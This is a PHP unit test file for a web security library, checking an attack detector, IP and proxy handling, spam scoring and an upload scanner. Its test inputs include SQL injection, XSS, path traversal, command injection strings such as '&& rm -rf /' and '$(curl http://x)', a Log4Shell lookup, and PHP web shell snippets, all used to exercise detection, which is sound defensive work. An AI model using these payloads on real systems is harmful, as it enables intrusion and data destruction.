<?php
// php tests/unit.php  (no database needed)
if (PHP_SAPI !== 'cli') { exit; }
require dirname(__DIR__) . '/src/bootstrap.php';
use SecurityAgent\{Detector, Ip, Scanner, Spam};

$fail = $n = 0;
function check(string $name, bool $ok): void { global $fail, $n; $n++; if (!$ok) { $fail++; echo "FAIL $name\n"; } }

foreach ([
    'sqli' => ["1' OR '1'='1", "' or 1=1-- ", "1 UNION SELECT user,pass FROM users", "1/**/UNION/**/SELECT/**/1,2", "1 /*!50000UNION*/ /*!50000SELECT*/ 1,2",
        "1; DROP TABLE users", "1 AND SLEEP(5)", "admin'-- ", "1 or 1=1", "%2527%2520OR%25201%253D1", "1' and extractvalue(1,2)"],
    'xss' => ['<script>alert(1)</script>', '<img src=x onerror=alert(1)>', '<svg/onload=alert(1)>', '<a href="javascript:alert(1)">x</a>', '&lt;script&gt;alert(1)', '%3Cscript%3E', 'javascript:alert(1)'],
    'traversal' => ['../../../etc/hosts', '/etc/passwd', '..%2f..%2fx', 'php://filter/convert.base64-encode/resource=index', "a.php\0.jpg"],
    'command' => ['; cat /etc/hosts', '| whoami', '$(curl http://x)', '`id`', '&& rm -rf /'],
    'code' => ['<?php echo 1;', '${jndi:ldap://x}', '{{ self.__class__ }}', 'O:8:"stdClass":0:{}', 'eval($_POST[1])'],
] as $type => $list) {
    foreach ($list as $s) { $m = Detector::match($s); check("attack $s", $m !== null && $m[0] === $type); }
}
foreach (["It's a nice day, isn't it?", "O'Brien and O'Neil", 'Please select one from the union list', 'Tom & Jerry; cats and dogs', 'JavaScript: The Good Parts',
    'price < 100 and size > 5', 'ආයුබෝවන්! මිල කීයද?', '100% cotton', 'a@b.com', 'I use curl and wget; both are fine', 'Drop the table off at 5', '{"a":[1,2]}',
    'https://example.com/?a=1&b=2', 'He said "yes" or "no" to me', 'GA1.2.1234567.1700000000', 'C# and F# developer', 'Rs. 500/= only', 'She said "wait" and left the union; select items ship free',
] as $s) { $m = Detector::match($s); check("normal text: $s " . json_encode($m), $m === null); }

check('v4 range', Ip::inAny('203.0.113.77', ['203.0.113.0/24']) && !Ip::inAny('203.0.114.1', ['203.0.113.0/24']));
check('v6 range', Ip::inAny('2001:db8::5', ['2001:db8::/32']) && !Ip::inAny('2001:db9::5', ['2001:db8::/32']));
check('zero range', Ip::inAny('8.8.8.8', ['0.0.0.0/0']) && !Ip::inAny('2001:db8::1', ['0.0.0.0/0']));
check('mapped', Ip::subject('::ffff:1.2.3.4') === '1.2.3.4');
check('v6 subject', Ip::subject('2001:db8:1:2:3::9') === '2001:db8:1:2::/64');
foreach (['x', '1.2.3.4/33', '1.2.3.4/-1', '', '1.2.3'] as $bad) { check("bad cidr $bad", Ip::range($bad) === null); }
$c = ['trust_cloudflare' => true, 'trusted_proxies' => []];
check('spoofed header ignored', Ip::client(['REMOTE_ADDR' => '9.9.9.9', 'HTTP_X_FORWARDED_FOR' => '1.1.1.1', 'HTTP_CF_CONNECTING_IP' => '1.1.1.1'], $c) === '9.9.9.9');
check('cloudflare', Ip::client(['REMOTE_ADDR' => '172.64.0.1', 'HTTP_CF_CONNECTING_IP' => '5.6.7.8'], $c) === '5.6.7.8');
$c['trusted_proxies'] = ['10.0.0.0/8'];
check('proxy chain', Ip::client(['REMOTE_ADDR' => '10.0.0.1', 'HTTP_X_FORWARDED_FOR' => '1.1.1.1, 5.6.7.8, 10.0.0.2'], $c) === '5.6.7.8');
check('shared', Ip::isShared('10.1.1.1') && Ip::isShared('172.64.0.1') && !Ip::isShared('8.8.8.8'));

$c = require dirname(__DIR__) . '/config.sample.php';
$c['secret'] = str_repeat('s', 32);
$score = static function (array $p, bool $need = false) use ($c) { return Spam::score($p, $c, $need)['score']; };
$t = (string) (time() - 30); $token = "$t." . hash_hmac('sha256', $t, $c['secret']);
check('normal form', $score(['name' => 'Nimal', 'msg' => 'See https://example.com please', Spam::TOKEN => $token, Spam::HONEYPOT => ''], true) === 0);
check('honeypot', $score([Spam::HONEYPOT => 'x']) >= 60);
check('no token', $score(['msg' => 'hi'], true) >= 60);
check('forged token', $score(['msg' => 'hi', Spam::TOKEN => "$t.x"], true) >= 60);
check('words', $score(['msg' => 'Online casino! casino bonus http://x']) >= 60);
check('one word is not spam', $score(['msg' => 'They sold viagra']) < 60);
check('links', $score(['msg' => str_repeat('http://a.b ', 6)]) >= 60);

$tmp = tempnam(sys_get_temp_dir(), 'sa');
$up = static function (string $name, string $data) use ($tmp, $c) { file_put_contents($tmp, $data); return Scanner::checkUpload($name, $tmp, $c)['rule'] ?? null; };
$png = base64_decode('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==');
check('good png', $up('a.png', $png) === null);
check('good text', $up('notes.txt', 'hello') === null);
check('php upload', $up('a.PhP', 'x') === 'blocked-extension');
check('double ext', $up('a.php.jpg', $png) === 'blocked-extension');
check('trailing dot', $up('a.php.', 'x') === 'blocked-extension');
check('htaccess', $up('.htaccess', 'x') === 'blocked-extension');
check('name containing php', $up('my-php-notes.txt', 'x') === null);
check('php in png', $up('a.png', $png . '<?php system($_GET[0]);') === 'php-hidden-in-file');
check('fake image', $up('a.jpg', 'MZ....') === 'not-an-image');
check('svg script', $up('a.svg', '<svg onload="x()"/>') === 'svg-script');
check('eicar', $up('a.txt', 'X5O!P%@AP[4\PZX54(P^)7CC)7}$' . 'EICAR-STANDARD-' . 'ANTIVIRUS-TEST-FILE!$H+H*') === 'eicar-test-virus');
unlink($tmp);
foreach (['<?php eval($_POST["x"]);', '<?php $_GET["a"]($_GET["b"]);', '<?php eval(base64_decode("aa"));', '<?php echo `$_GET[c]`;', '<?php system(trim($_GET["c"]));'] as $s) {
    check("shell $s", Scanner::signature($s, 'php') !== null);
}
check('normal php', Scanner::signature('<?php $name = trim($_POST["name"]); echo htmlspecialchars($name); $x = base64_decode($y);', 'php') === null);

echo $fail ? "$fail of $n failed\n" : "All $n unit tests passed\n";
exit($fail ? 1 : 0);
